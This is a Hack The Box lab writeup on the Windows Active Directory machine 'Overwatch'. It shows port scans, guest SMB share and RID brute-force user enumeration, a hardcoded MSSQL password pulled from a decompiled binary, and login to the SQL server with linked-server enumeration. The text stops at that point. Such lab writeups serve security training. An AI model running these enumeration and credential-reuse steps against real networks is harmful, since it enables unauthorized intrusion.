---
title: 'HTB Overwatch: Windows AD Machine Writeup'
description: 'HTB Overwatch writeup: enumeration, AD attacks, privilege escalation and root.'
date: 2026-01-25
last_modified_at: 2026-01-25
categories:
- Walkthroughs
tags:
- htb
- walkthrough
- windows
- active-directory
- privesc
- mimikatz
- secretsdump
- medium
author: Nab6eel
layout: post
image: /assets/img/posts/overwatch/cover.png
target_type: Machine
os: Windows
difficulty: Medium
---

Medium/Windows

# Enumeration

## Rustscan

```
rustscan -a 10.129.15.35
```

```
Open 10.129.15.35:53
Open 10.129.15.35:88
Open 10.129.15.35:135
Open 10.129.15.35:139
Open 10.129.15.35:389
Open 10.129.15.35:445
Open 10.129.15.35:464
Open 10.129.15.35:593
Open 10.129.15.35:636
Open 10.129.15.35:3268
Open 10.129.15.35:3269
Open 10.129.15.35:3389
Open 10.129.15.35:5985
Open 10.129.15.35:6520
Open 10.129.15.35:9389
Open 10.129.15.35:49669
Open 10.129.15.35:49664
Open 10.129.15.35:52354
Open 10.129.15.35:52863
Open 10.129.15.35:53243
Open 10.129.15.35:53242
Open 10.129.15.35:55958
```

## Nmap

```
PORT      STATE    SERVICE       REASON          VERSION
53/tcp    open     domain        syn-ack ttl 127 Simple DNS Plus
88/tcp    open     kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-01-25 09:04:53Z)
135/tcp   open     msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open     netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open     ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: overwatch.htb0., Site: Default-First-Site-Name)
445/tcp   open     microsoft-ds? syn-ack ttl 127
464/tcp   open     kpasswd5?     syn-ack ttl 127
593/tcp   open     ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open     tcpwrapped    syn-ack ttl 127
3268/tcp  open     ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: overwatch.htb0., Site: Default-First-Site-Name)
3269/tcp  open     tcpwrapped    syn-ack ttl 127
3389/tcp  open     ms-wbt-server syn-ack ttl 127 Microsoft Terminal Services
|_ssl-date: 2026-01-25T09:06:35+00:00; 0s from scanner time.
| rdp-ntlm-info:
|   Target_Name: OVERWATCH
|   NetBIOS_Domain_Name: OVERWATCH
|   NetBIOS_Computer_Name: S200401
|   DNS_Domain_Name: overwatch.htb
|   DNS_Computer_Name: S200401.overwatch.htb
|   DNS_Tree_Name: overwatch.htb
|   Product_Version: 10.0.20348
|_  System_Time: 2026-01-25T09:05:57+00:00
| ssl-cert: Subject: commonName=S200401.overwatch.htb
| Issuer: commonName=S200401.overwatch.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-12-07T15:16:06
| Not valid after:  2026-06-08T15:16:06
| MD5:   0da8:f9a5:d788:e363:07b1:5f70:6524:ffcb
| SHA-1: 3287:c62d:4408:7fbb:4038:00b3:32fa:da67:fb22:14bc
| -----BEGIN CERTIFICATE-----
| MIIC7jCCAdagAwIBAgIQQB+9JS5+iIRHlnVDL5wRazANBgkqhkiG9w0BAQsFADAg
| MR4wHAYDVQQDExVTMjAwNDAxLm92ZXJ3YXRjaC5odGIwHhcNMjUxMjA3MTUxNjA2
| WhcNMjYwNjA4MTUxNjA2WjAgMR4wHAYDVQQDExVTMjAwNDAxLm92ZXJ3YXRjaC5o
| dGIwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQDmHUjAEelxLdt0uNeO
| ah2/XpNZQsIekINBswk9QIsJPsCdFScs60OIcc+kq9JyruEYQ44SGcnAMdRM1Aal
| mhhyLcJ0BX1pqcFQASSHbClRBwzW8O+7cZaWrVRV8l616Q9dOBVqtMMe7gK/qfOF
| mdE21VNURJ4LcDQ2BUBBjy0MKcCEEImly3cCyKyS7gCHi5VZ6GlShWykPSDq75Ob
| eM3S3zrbxogClJDUmfvay9vCRVyn33DW3Bf35dno2aEaYHzg9JMboey/XfgCNxQE
| wx7/GVjFxMo4CV3uZuDEPwaKH9S89Ta56Fgg3GcRCXrFqdhTN5Y+OJ2Ej/C4Jg0F
| j2wRAgMBAAGjJDAiMBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDAN
| BgkqhkiG9w0BAQsFAAOCAQEAeR1mQymcP9NndxSFRjKvk+J9t0peN+caudPqj0nU
| MrlmzV05FyNCo3AiaoLRPBg6f29dqps/H2aJPzA8E3thAdNEgnAisbDWve6Ze1Pc
| XD0iUbe/KCIhqeRTpcD57UPjBb45lTcocPDLXlz5X4iFUhEiWqJXwkCnyNM+bgZl
| uPzaH52mU+sBikSLQfAppkg5MwRA+sCK8QhivS7BcwkolFrciEpWmlr0bHS0lCiR
| xlt1TwWNi2qGwnTfrO1Kag1P/Ky10JP3+X1r/KXb+71R3KwxCW/Bs9w6ZkCcwOLp
| 1lI8KPv4qke+B5jnwoDg+7x+0kZL3G2IT4atv6rCfYHooA==
|_-----END CERTIFICATE-----
5985/tcp  open     http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
6520/tcp  open     ms-sql-s      syn-ack ttl 127 Microsoft SQL Server 2022 16.00.1000.00; RTM
| ms-sql-ntlm-info:
|   10.129.15.35:6520:
|     Target_Name: OVERWATCH
|     NetBIOS_Domain_Name: OVERWATCH
|     NetBIOS_Computer_Name: S200401
|     DNS_Domain_Name: overwatch.htb
|     DNS_Computer_Name: S200401.overwatch.htb
|     DNS_Tree_Name: overwatch.htb
|_    Product_Version: 10.0.20348
| ms-sql-info:
|   10.129.15.35:6520:
|     Version:
|       name: Microsoft SQL Server 2022 RTM
|       number: 16.00.1000.00
|       Product: Microsoft SQL Server 2022
|       Service pack level: RTM
|       Post-SP patches applied: false
|_    TCP port: 6520
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Issuer: commonName=SSL_Self_Signed_Fallback
| Public Key type: rsa
| Public Key bits: 3072
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-01-25T00:18:52
| Not valid after:  2056-01-25T00:18:52
| MD5:   e411:9121:a9a4:ad45:2f96:6024:1d04:faec
| SHA-1: 6ed3:822d:542e:ceea:8e2d:66fd:b530:ebfe:0d0d:e503
| -----BEGIN CERTIFICATE-----
| MIIEADCCAmigAwIBAgIQYQLx6kYji5dB5MlEWjfo3TANBgkqhkiG9w0BAQsFADA7
| MTkwNwYDVQQDHjAAUwBTAEwAXwBTAGUAbABmAF8AUwBpAGcAbgBlAGQAXwBGAGEA
| bABsAGIAYQBjAGswIBcNMjYwMTI1MDAxODUyWhgPMjA1NjAxMjUwMDE4NTJaMDsx
| OTA3BgNVBAMeMABTAFMATABfAFMAZQBsAGYAXwBTAGkAZwBuAGUAZABfAEYAYQBs
| AGwAYgBhAGMAazCCAaIwDQYJKoZIhvcNAQEBBQADggGPADCCAYoCggGBAMIlSXta
| +Ur0w8VAM/c4c2pO8XWUbrJfQUGxr0mPDziuqkisLqIZ9WupkWGO5ZDw75qyCBnu
| zCSZGrYYCnJBbuFfGenRT5Q4jsT02hZVCk/QzR+bauK+Fs9MsqTDPyi485BA9AnV
| KYhHITHsVNNycV5WP6keFTGE2+UBea8hMgH0HTGs/hxafmS0jla1fIHhvHOwyXrJ
| Hu7ps9D8zQ6zpPzqvs02fX3iQwYs/1KZG27KEHWonrbOPf1+lxdzgfYEncrmacq1
| Dnw+/Z8jdvSkdbGkP30sK4f+HfTfnM1ik4O8QRDL5u77ybmDmlBBjfWxVfg+cjn1
| tvQjwRTZXrwvKTORJ826DPHTzS30v4yHxIwf6qhtpwjeWQDDyE3MUJ97gu6wC9Pm
| UVVT5ghinSlLPxilodnVgx1qLnNk4YH9rvY5uvA0XjaSFPhjW2JOKT7e3ApP1/Yc
| R3Uu6dgjcEBBc2/c/EMbZOPW2FkNdHHsAXB/JdCSrpmqapEP6hXI79/DAQIDAQAB
| MA0GCSqGSIb3DQEBCwUAA4IBgQCIsLwrd27eqw9XEFCOAlzc3lIzSl8uMEV6WhOd
| /v4/eSDcXuoMGmXt3b/XYKpzZfn4M19FqtmZCWANLzdxnROorswx6q0qqA6+pxEd
| +eHgMt2u1Zx7fbrL3VQ/Hos6CR3vlnCprAuR2sd1/LHE7A6/qD+uEgZV/wX9oi5G
| zAVSakH0FYTe3qYruzDNyytu3sgcGKKUw0BN0Ra6A80/MLGPwIRlRvKrE2baiIn2
| B15QmkUnR6Dl1GrS0P5yiXN/FspiESc7e787e10RQp2fvb81JyrfT+CThtpy1p7Q
| DOnZZbZZZ4bh7MqowJa2/yI+EzXTqm+XrMcgXhO6tmX/buohZRdg+xVzMqG+dIj5
| lFnI5XLefQZ8QeIWUF9F4YVFXoiK47/4Ms8hkdpLKdgXI40RdMtIhP2quC01Dx3N
| qiyb8hkBPuy0CoWWaJCkmWa3zrmL9dd+UKoYeuwDuJNGQVjqGVTOGPrSQlhvl5L2
| Q5ONuhqUkM6tGLTtXjEv3SROCZQ=
|_-----END CERTIFICATE-----
|_ssl-date: 2026-01-25T09:06:35+00:00; 0s from scanner time.
9389/tcp  open     mc-nmf        syn-ack ttl 127 .NET Message Framing
49664/tcp open     msrpc         syn-ack ttl 127 Microsoft Windows RPC
49669/tcp open     msrpc         syn-ack ttl 127 Microsoft Windows RPC
52354/tcp filtered unknown       no-response
52863/tcp open     msrpc         syn-ack ttl 127 Microsoft Windows RPC
53242/tcp open     ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
53243/tcp open     msrpc         syn-ack ttl 127 Microsoft Windows RPC
55958/tcp open     msrpc         syn-ack ttl 127 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022 (88%)
OS CPE: cpe:/o:microsoft:windows_server_2022
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Microsoft Windows Server 2022 (88%)
No exact OS matches for host (test conditions non-ideal).
TCP/IP fingerprint:
SCAN(V=7.95%E=4%D=1/25%OT=53%CT=%CU=%PV=Y%DS=2%DC=T%G=N%TM=6975DD23%P=x86_64-pc-linux-gnu)
SEQ(SP=103%GCD=1%ISR=10D%TI=I%TS=A)
SEQ(SP=107%GCD=1%ISR=10E%TI=I%II=I%SS=S%TS=A)
OPS(O1=M442NW8ST11%O2=M442NW8ST11%O3=M442NW8NNT11%O4=M442NW8ST11%O5=M442NW8ST11%O6=M442ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M442NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=Y%DFI=N%TG=80%CD=Z)

Uptime guess: 0.368 days (since Sun Jan 25 05:46:29 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=263 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: S200401; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 43851/tcp): CLEAN (Timeout)
|   Check 2 (port 7965/tcp): CLEAN (Timeout)
|   Check 3 (port 57626/udp): CLEAN (Timeout)
|   Check 4 (port 35443/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time:
|   date: 2026-01-25T09:05:59
|_  start_date: N/A
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
```

- DNS_Domain_Name: overwatch.htb

- DNS_Computer_Name: S200401.overwatch.htb

- Microsoft SQL Server 2022 RTM on port 6520

### SMB share

```
┌──(kali㉿kali)-[~]
└─$ nxc smb overwatch.htb -u 'guest' -p '' --shares
SMB         10.129.15.35    445    S200401          [*] Windows Server 2022 Build 20348 x64 (name:S200401) (domain:overwatch.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.15.35    445    S200401          [+] overwatch.htb\guest:
SMB         10.129.15.35    445    S200401          [*] Enumerated shares
SMB         10.129.15.35    445    S200401          Share           Permissions     Remark
SMB         10.129.15.35    445    S200401          -----           -----------     ------
SMB         10.129.15.35    445    S200401          ADMIN$                          Remote Admin
SMB         10.129.15.35    445    S200401          C$                              Default share
SMB         10.129.15.35    445    S200401          IPC$            READ            Remote IPC
SMB         10.129.15.35    445    S200401          NETLOGON                        Logon server share
SMB         10.129.15.35    445    S200401          software$       READ
SMB         10.129.15.35    445    S200401          SYSVOL                          Logon server share
```

- Software$ is READ Permitted share

## SMB users Enum

```
┌──(kali㉿kali)-[~]
└─$ nxc smb overwatch.htb -u 'guest' -p '' --rid-brute
SMB         10.129.15.35    445    S200401          [*] Windows Server 2022 Build 20348 x64 (name:S200401) (domain:overwatch.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.15.35    445    S200401          [+] overwatch.htb\guest:
SMB         10.129.15.35    445    S200401          498: OVERWATCH\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.15.35    445    S200401          500: OVERWATCH\Administrator (SidTypeUser)
SMB         10.129.15.35    445    S200401          501: OVERWATCH\Guest (SidTypeUser)
SMB         10.129.15.35    445    S200401          502: OVERWATCH\krbtgt (SidTypeUser)
SMB         10.129.15.35    445    S200401          512: OVERWATCH\Domain Admins (SidTypeGroup)
SMB         10.129.15.35    445    S200401          513: OVERWATCH\Domain Users (SidTypeGroup)
SMB         10.129.15.35    445    S200401          514: OVERWATCH\Domain Guests (SidTypeGroup)
SMB         10.129.15.35    445    S200401          515: OVERWATCH\Domain Computers (SidTypeGroup)
SMB         10.129.15.35    445    S200401          516: OVERWATCH\Domain Controllers (SidTypeGroup)
SMB         10.129.15.35    445    S200401          517: OVERWATCH\Cert Publishers (SidTypeAlias)
SMB         10.129.15.35    445    S200401          518: OVERWATCH\Schema Admins (SidTypeGroup)
SMB         10.129.15.35    445    S200401          519: OVERWATCH\Enterprise Admins (SidTypeGroup)
SMB         10.129.15.35    445    S200401          520: OVERWATCH\Group Policy Creator Owners (SidTypeGroup)
SMB         10.129.15.35    445    S200401          521: OVERWATCH\Read-only Domain Controllers (SidTypeGroup)
SMB         10.129.15.35    445    S200401          522: OVERWATCH\Cloneable Domain Controllers (SidTypeGroup)
SMB         10.129.15.35    445    S200401          525: OVERWATCH\Protected Users (SidTypeGroup)
SMB         10.129.15.35    445    S200401          526: OVERWATCH\Key Admins (SidTypeGroup)
SMB         10.129.15.35    445    S200401          527: OVERWATCH\Enterprise Key Admins (SidTypeGroup)
SMB         10.129.15.35    445    S200401          553: OVERWATCH\RAS and IAS Servers (SidTypeAlias)
SMB         10.129.15.35    445    S200401          571: OVERWATCH\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.129.15.35    445    S200401          572: OVERWATCH\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.129.15.35    445    S200401          1000: OVERWATCH\S200401$ (SidTypeUser)
SMB         10.129.15.35    445    S200401          1101: OVERWATCH\DnsAdmins (SidTypeAlias)
SMB         10.129.15.35    445    S200401          1102: OVERWATCH\DnsUpdateProxy (SidTypeGroup)
SMB         10.129.15.35    445    S200401          1103: OVERWATCH\SQLServer2005SQLBrowserUser$S200401 (SidTypeAlias)
SMB         10.129.15.35    445    S200401          1104: OVERWATCH\sqlsvc (SidTypeUser)
SMB         10.129.15.35    445    S200401          1105: OVERWATCH\sqlmgmt (SidTypeUser)
SMB         10.129.15.35    445    S200401          1106: OVERWATCH\SQL03$ (SidTypeUser)
SMB         10.129.15.35    445    S200401          1107: OVERWATCH\NB001$ (SidTypeUser)
SMB         10.129.15.35    445    S200401          1108: OVERWATCH\NB002$ (SidTypeUser)
SMB         10.129.15.35    445    S200401          1109: OVERWATCH\FILE01$ (SidTypeUser)
SMB         10.129.15.35    445    S200401          1110: OVERWATCH\S200400$ (SidTypeUser)
SMB         10.129.15.35    445    S200401          1111: OVERWATCH\employees (SidTypeGroup)
SMB         10.129.15.35    445    S200401          1112: OVERWATCH\Charlie.Moss (SidTypeUser)
SMB         10.129.15.35    445    S200401          1113: OVERWATCH\Tracy.Burns (SidTypeUser)
SMB         10.129.15.35    445    S200401          1114: OVERWATCH\Kathryn.Bryan (SidTypeUser)
SMB         10.129.15.35    445    S200401          1115: OVERWATCH\Rachael.Thomas (SidTypeUser)
SMB         10.129.15.35    445    S200401          1116: OVERWATCH\Aimee.Smith (SidTypeUser)
SMB         10.129.15.35    445    S200401          1117: OVERWATCH\Duncan.Freeman (SidTypeUser)
SMB         10.129.15.35    445    S200401          1118: OVERWATCH\John.Begum (SidTypeUser)
SMB         10.129.15.35    445    S200401          1119: OVERWATCH\Bernard.Hilton (SidTypeUser)
SMB         10.129.15.35    445    S200401          1120: OVERWATCH\Kim.Hargreaves (SidTypeUser)
SMB         10.129.15.35    445    S200401          1121: OVERWATCH\Douglas.Burrows (SidTypeUser)
SMB         10.129.15.35    445    S200401          1122: OVERWATCH\Carole.Murray (SidTypeUser)
SMB         10.129.15.35    445    S200401          1123: OVERWATCH\Olivia.Quinn (SidTypeUser)
SMB         10.129.15.35    445    S200401          1124: OVERWATCH\Trevor.Baker (SidTypeUser)
SMB         10.129.15.35    445    S200401          1125: OVERWATCH\Kenneth.Dennis (SidTypeUser)
SMB         10.129.15.35    445    S200401          1126: OVERWATCH\Jeremy.Marshall (SidTypeUser)
SMB         10.129.15.35    445    S200401          1127: OVERWATCH\Jodie.Jones (SidTypeUser)
SMB         10.129.15.35    445    S200401          1128: OVERWATCH\Thomas.Lee (SidTypeUser)
SMB         10.129.15.35    445    S200401          1129: OVERWATCH\Terence.Matthews (SidTypeUser)
SMB         10.129.15.35    445    S200401          1130: OVERWATCH\Colin.Roberts (SidTypeUser)
SMB         10.129.15.35    445    S200401          1131: OVERWATCH\Aaron.Robinson (SidTypeUser)
SMB         10.129.15.35    445    S200401          1132: OVERWATCH\Amanda.Jenkins (SidTypeUser)
SMB         10.129.15.35    445    S200401          1133: OVERWATCH\Debra.Arnold (SidTypeUser)
SMB         10.129.15.35    445    S200401          1134: OVERWATCH\Michelle.Willis (SidTypeUser)
SMB         10.129.15.35    445    S200401          1135: OVERWATCH\Kayleigh.Jones (SidTypeUser)
SMB         10.129.15.35    445    S200401          1136: OVERWATCH\Adam.Russell (SidTypeUser)
SMB         10.129.15.35    445    S200401          1137: OVERWATCH\Tracey.Kelly (SidTypeUser)
SMB         10.129.15.35    445    S200401          1138: OVERWATCH\Bethan.Dale (SidTypeUser)
SMB         10.129.15.35    445    S200401          1139: OVERWATCH\Mandy.Wood (SidTypeUser)
SMB         10.129.15.35    445    S200401          1140: OVERWATCH\Jenna.Phillips (SidTypeUser)
SMB         10.129.15.35    445    S200401          1141: OVERWATCH\Carole.Yates (SidTypeUser)
SMB         10.129.15.35    445    S200401          1142: OVERWATCH\Graham.Perry (SidTypeUser)
SMB         10.129.15.35    445    S200401          1143: OVERWATCH\Catherine.Griffiths (SidTypeUser)
SMB         10.129.15.35    445    S200401          1144: OVERWATCH\Shaun.Jackson (SidTypeUser)
SMB         10.129.15.35    445    S200401          1145: OVERWATCH\Bethan.Rogers (SidTypeUser)
SMB         10.129.15.35    445    S200401          1146: OVERWATCH\Ellie.Singh (SidTypeUser)
SMB         10.129.15.35    445    S200401          1147: OVERWATCH\Marie.Allan (SidTypeUser)
SMB         10.129.15.35    445    S200401          1148: OVERWATCH\Patrick.Holmes (SidTypeUser)
SMB         10.129.15.35    445    S200401          1149: OVERWATCH\Victor.Hopkins (SidTypeUser)
SMB         10.129.15.35    445    S200401          1150: OVERWATCH\Geraldine.Harper (SidTypeUser)
SMB         10.129.15.35    445    S200401          1151: OVERWATCH\George.Todd (SidTypeUser)
SMB         10.129.15.35    445    S200401          1152: OVERWATCH\Karl.Smith (SidTypeUser)
SMB         10.129.15.35    445    S200401          1153: OVERWATCH\Jacqueline.Norton (SidTypeUser)
SMB         10.129.15.35    445    S200401          1154: OVERWATCH\Frederick.Murray (SidTypeUser)
SMB         10.129.15.35    445    S200401          1155: OVERWATCH\Joe.Pearce (SidTypeUser)
SMB         10.129.15.35    445    S200401          1156: OVERWATCH\Paul.Collins (SidTypeUser)
SMB         10.129.15.35    445    S200401          1157: OVERWATCH\Damien.Edwards (SidTypeUser)
SMB         10.129.15.35    445    S200401          1158: OVERWATCH\Eileen.Phillips (SidTypeUser)
SMB         10.129.15.35    445    S200401          1159: OVERWATCH\Carl.Johnson (SidTypeUser)
SMB         10.129.15.35    445    S200401          1160: OVERWATCH\Kevin.Newton (SidTypeUser)
SMB         10.129.15.35    445    S200401          1161: OVERWATCH\Natalie.Higgins (SidTypeUser)
SMB         10.129.15.35    445    S200401          1162: OVERWATCH\Francis.Weston (SidTypeUser)
SMB         10.129.15.35    445    S200401          1163: OVERWATCH\Benjamin.Davison (SidTypeUser)
SMB         10.129.15.35    445    S200401          1164: OVERWATCH\Martin.Kemp (SidTypeUser)
SMB         10.129.15.35    445    S200401          1165: OVERWATCH\Angela.Jones (SidTypeUser)
SMB         10.129.15.35    445    S200401          1166: OVERWATCH\Gareth.Ahmed (SidTypeUser)
SMB         10.129.15.35    445    S200401          1167: OVERWATCH\Deborah.Morgan (SidTypeUser)
SMB         10.129.15.35    445    S200401          1168: OVERWATCH\Grace.Taylor (SidTypeUser)
SMB         10.129.15.35    445    S200401          1169: OVERWATCH\Roger.Hughes (SidTypeUser)
SMB         10.129.15.35    445    S200401          1170: OVERWATCH\Albert.Barrett (SidTypeUser)
SMB         10.129.15.35    445    S200401          1171: OVERWATCH\Grace.Curtis (SidTypeUser)
SMB         10.129.15.35    445    S200401          1172: OVERWATCH\Marilyn.Griffiths (SidTypeUser)
SMB         10.129.15.35    445    S200401          1173: OVERWATCH\Tracey.Barker (SidTypeUser)
SMB         10.129.15.35    445    S200401          1174: OVERWATCH\Suzanne.Hughes (SidTypeUser)
SMB         10.129.15.35    445    S200401          1175: OVERWATCH\Timothy.Jackson (SidTypeUser)
SMB         10.129.15.35    445    S200401          1176: OVERWATCH\Beverley.Thompson (SidTypeUser)
SMB         10.129.15.35    445    S200401          1177: OVERWATCH\Clare.Bartlett (SidTypeUser)
SMB         10.129.15.35    445    S200401          1178: OVERWATCH\Irene.Johnson (SidTypeUser)
SMB         10.129.15.35    445    S200401          1179: OVERWATCH\Bernard.Wood (SidTypeUser)
SMB         10.129.15.35    445    S200401          1180: OVERWATCH\Frank.McCarthy (SidTypeUser)
SMB         10.129.15.35    445    S200401          1181: OVERWATCH\Elaine.Page (SidTypeUser)
SMB         10.129.15.35    445    S200401          1182: OVERWATCH\Elaine.Walker (SidTypeUser)
SMB         10.129.15.35    445    S200401          1183: OVERWATCH\Mohammad.Hill (SidTypeUser)
SMB         10.129.15.35    445    S200401          1184: OVERWATCH\Glenn.Field (SidTypeUser)
SMB         10.129.15.35    445    S200401          1185: OVERWATCH\Deborah.Martin (SidTypeUser)
SMB         10.129.15.35    445    S200401          1186: OVERWATCH\Gail.Sullivan (SidTypeUser)
SMB         10.129.15.35    445    S200401          1187: OVERWATCH\Maureen.Kirby (SidTypeUser)
SMB         10.129.15.35    445    S200401          1188: OVERWATCH\Georgina.Chambers (SidTypeUser)
SMB         10.129.15.35    445    S200401          1189: OVERWATCH\Philip.Harris (SidTypeUser)
SMB         10.129.15.35    445    S200401          1190: OVERWATCH\Samantha.Scott (SidTypeUser)
SMB         10.129.15.35    445    S200401          1191: OVERWATCH\Ann.Hill (SidTypeUser)
SMB         10.129.15.35    445    S200401          1192: OVERWATCH\Chloe.Cox (SidTypeUser)
SMB         10.129.15.35    445    S200401          1193: OVERWATCH\Jamie.Gough (SidTypeUser)
SMB         10.129.15.35    445    S200401          1194: OVERWATCH\Frederick.Hussain (SidTypeUser)
SMB         10.129.15.35    445    S200401          1195: OVERWATCH\Dean.Hobbs (SidTypeUser)
SMB         10.129.15.35    445    S200401          1196: OVERWATCH\Danielle.Moore (SidTypeUser)
SMB         10.129.15.35    445    S200401          1197: OVERWATCH\Timothy.Smith (SidTypeUser)
SMB         10.129.15.35    445    S200401          1198: OVERWATCH\Declan.Stone (SidTypeUser)
SMB         10.129.15.35    445    S200401          1199: OVERWATCH\Jacob.Wilson (SidTypeUser)
SMB         10.129.15.35    445    S200401          1200: OVERWATCH\Gary.Elliott (SidTypeUser)
SMB         10.129.15.35    445    S200401          1201: OVERWATCH\Peter.Slater (SidTypeUser)
SMB         10.129.15.35    445    S200401          1202: OVERWATCH\Louise.Walton (SidTypeUser)
SMB         10.129.15.35    445    S200401          1203: OVERWATCH\Brett.Haynes (SidTypeUser)
SMB         10.129.15.35    445    S200401          1204: OVERWATCH\Elliot.Green (SidTypeUser)
SMB         10.129.15.35    445    S200401          1205: OVERWATCH\Wendy.Williams (SidTypeUser)
SMB         10.129.15.35    445    S200401          1206: OVERWATCH\Graham.Parker (SidTypeUser)
SMB         10.129.15.35    445    S200401          1207: OVERWATCH\Abdul.Stevens (SidTypeUser)
SMB         10.129.15.35    445    S200401          1208: OVERWATCH\Brett.Bailey (SidTypeUser)
SMB         10.129.15.35    445    S200401          1209: OVERWATCH\Benjamin.Harrison (SidTypeUser)
SMB         10.129.15.35    445    S200401          1210: OVERWATCH\Emily.Cooper (SidTypeUser)
SMB         10.129.15.35    445    S200401          1211: OVERWATCH\Roger.Spencer (SidTypeUser)
```

```
┌──(kali㉿kali)-[~]
└─$ smbclient //overwatch.htb/software$ -U 'guest' -p ''
Password for [WORKGROUP\guest]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                  DH        0  Sat May 17 06:57:07 2025
  ..                                DHS        0  Thu Jan  1 12:16:47 2026
  Monitoring                         DH        0  Sat May 17 07:02:43 2025

		7147007 blocks of size 4096. 1777517 blocks available
smb: \> cd monitoring
smb: \monitoring\> ls
  .                                  DH        0  Sat May 17 07:02:43 2025
  ..                                 DH        0  Sat May 17 06:57:07 2025
  EntityFramework.dll                AH  4991352  Fri Apr 17 02:08:42 2020
  EntityFramework.SqlServer.dll      AH   591752  Fri Apr 17 02:08:56 2020
  EntityFramework.SqlServer.xml      AH   163193  Fri Apr 17 02:08:56 2020
  EntityFramework.xml                AH  3738289  Fri Apr 17 02:08:40 2020
  Microsoft.Management.Infrastructure.dll     AH    36864  Mon Jul 17 20:16:10 2017
  overwatch.exe                      AH     9728  Sat May 17 06:49:24 2025
  overwatch.exe.config               AH     2163  Sat May 17 06:32:30 2025
  overwatch.pdb                      AH    30208  Sat May 17 06:49:24 2025
  System.Data.SQLite.dll             AH   450232  Mon Sep 30 02:11:18 2024
  System.Data.SQLite.EF6.dll         AH   206520  Mon Sep 30 02:10:06 2024
  System.Data.SQLite.Linq.dll        AH   206520  Mon Sep 30 02:10:42 2024
  System.Data.SQLite.xml             AH  1245480  Sun Sep 29 00:18:00 2024
  System.Management.Automation.dll     AH   360448  Mon Jul 17 20:16:10 2017
  System.Management.Automation.xml     AH  7145771  Mon Jul 17 20:16:10 2017
  x64                                DH        0  Sat May 17 07:02:33 2025
  x86                                DH        0  Sat May 17 07:02:33 2025

		7147007 blocks of size 4096. 1777517 blocks available
```

- Download .xml files and .exe

### Overwatch.exe.config

![Overwatch(/assets/img/posts/overwatch/image.png)

### Analysis of overwatch.exe using dnspy

![Overwatch](/assets/img/posts/overwatch/Screenshot_2026-01-25_161101.png)

- Server= localhost

- Database=SecurityLogs

- User Id= sqlsvc

- Password= TI0LKcfHzZw1Vv

MSSQL user nmae and password found.

```
┌──(kali㉿kali)-[~/htb/overwatch/dnSpy]
└─$ mssqlclient.py 'sqlsvc:TI0LKcfHzZw1Vv@overwatch.htb' -target-ip 10.129.15.35 -port 6520 -windows-auth
Impacket v0.14.0.dev0+20251107.4500.2f1d6eb2 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(S200401\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(S200401\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (OVERWATCH\sqlsvc  guest@master)>
```

```
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> enum_links
SRV_NAME             SRV_PROVIDERNAME   SRV_PRODUCT   SRV_DATASOURCE       SRV_PROVIDERSTRING   SRV_LOCATION   SRV_CAT
------------------   ----------------   -----------   ------------------   ------------------   ------------   -------
S200401\SQLEXPRESS   SQLNCLI            SQL Server    S200401\SQLEXPRESS   NULL                 NULL           NULL
SQL07                SQLNCLI            SQL Server    SQL07                NULL                 NULL           NULL
Linked Server   Local Login   Is Self Mapping   Remote Login
-------------   -----------   ---------------   ------------
```

```
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> enum_users
UserName             RoleName   LoginName          DefDBName   DefSchemaName       UserID                                                           SID
------------------   --------   ----------------   ---------   -------------   ----------   -----------------------------------------------------------
dbo                  db_owner   OVERWATCH\sqlsvc   master      dbo             b'1         '   b'01050000000000051500000002d9b7a6b0b75e51f445f10d50040000'
guest                public     NULL               NULL        guest           b'2         '                                                         b'00'
INFORMATION_SCHEMA   public     NULL               NULL        NULL            b'3         '                                                          NULL
